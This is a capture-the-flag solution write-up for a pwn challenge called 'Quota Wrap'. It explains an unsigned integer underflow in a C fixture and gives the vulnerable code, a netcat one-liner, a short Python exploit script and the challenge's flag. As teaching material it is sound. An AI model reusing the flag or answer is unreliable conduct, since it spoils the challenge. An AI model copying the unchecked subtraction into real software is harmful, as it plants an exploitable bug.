# Quota Wrap — Solution

**Category:** Pwn | **Points:** 100 | **Type:** DynamicContainer (isolated TCP service, `fixture.c` provided)

## Flag

```
TAS{262CCFB20ED98C138CC027870EC736F8F2F35967278AD23B330468581F91B61B}
```

---

## Vulnerability / Concept

**Unsigned integer underflow (wrap-around).**

The quota balance is a `uint32_t` that starts at `0`. The service lets you "cancel" at most 1 unit and subtracts it from the balance. Unsigned arithmetic in C wraps modulo 2³², so `0 - 1` does not become `-1`. It becomes `0xFFFFFFFF` = **4 294 967 295**. That is far above the `1 000 000` threshold that unlocks `win()`.

### Vulnerable code (from `fixture.c`, reformatted)

```c
uint32_t quota = 0;
unsigned int cancel = (unsigned int)strtoul(line, NULL, 10);
if (cancel > 1) return 0;          // only 0 or 1 allowed
quota -= cancel;                   // 0 - 1  ->  0xFFFFFFFF (wraps, no error)
if (quota > 1000000) win();        // win() -> puts(flag)
```

The service wrapper sends the flag to the process as its first stdin line. The first line you see is the banner `Send one request line`.

---

## Step-by-step Procedure

1. **Read the source.** The only input is a decimal number, `cancel`. It must be `0` or `1`, or the program exits.
2. **Trace both legal values:**
   - `cancel = 0` → `quota = 0` → `0 > 1000000` is false → nothing.
   - `cancel = 1` → `quota = 0 - 1` → wraps to `4294967295` → `> 1000000` is true → `win()`.
3. **Connect** to the instance and read the banner `Send one request line`.
4. **Send `1` and a newline.**
5. **Read the reply.** It is the flag.

---

## Key Insight

> "Subtract one from zero" in an **unsigned** type does not go negative. It wraps to the **maximum** value.
> The `cancel > 1` check limits *how much* you subtract, but it never checks *whether the balance can cover it*.

Only `1` works. `-1` does not, because `strtoul("-1")` returns `ULONG_MAX`, which is `> 1` and is rejected.

---

## Payload / Commands

### Exact payload

```
1
```

(ASCII `31 0a`.)

### Netcat one-liner

```bash
printf '1\n' | nc HOST PORT
```

### Python exploit (same as `exploit.py`)

```python
#!/usr/bin/env python3
import socket, sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "localhost"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 1337

s = socket.create_connection((HOST, PORT))
print("[*] Banner:", s.recv(1024).decode().strip())   # "Send one request line"
s.sendall(b"1\n")                                      # 0u - 1 = 0xFFFFFFFF > 1000000
print("[+] Flag:", s.recv(1024).decode().strip())
s.close()
```

Run: `python3 exploit.py HOST PORT`

Quick arithmetic check: `python3 -c "print((0 - 1) & 0xFFFFFFFF)"` → `4294967295`.

---

## Verification

1. **Local test** (Linux/WSL):
   ```bash
   gcc -w -o qw fixture.c
   printf 'PCC{TEST}\n1\n' | ./qw      # -> Send one request line / PCC{TEST}
   ```
   We ran this locally and it printed the test flag.
2. **Live:** the line after the banner is
   `TAS{262CCFB20ED98C138CC027870EC736F8F2F35967278AD23B330468581F91B61B}`,
   which has a prefix, `{`, exactly 64 uppercase hex characters, and `}`.
3. Submit the flag on the platform. A correct flag is accepted at once.
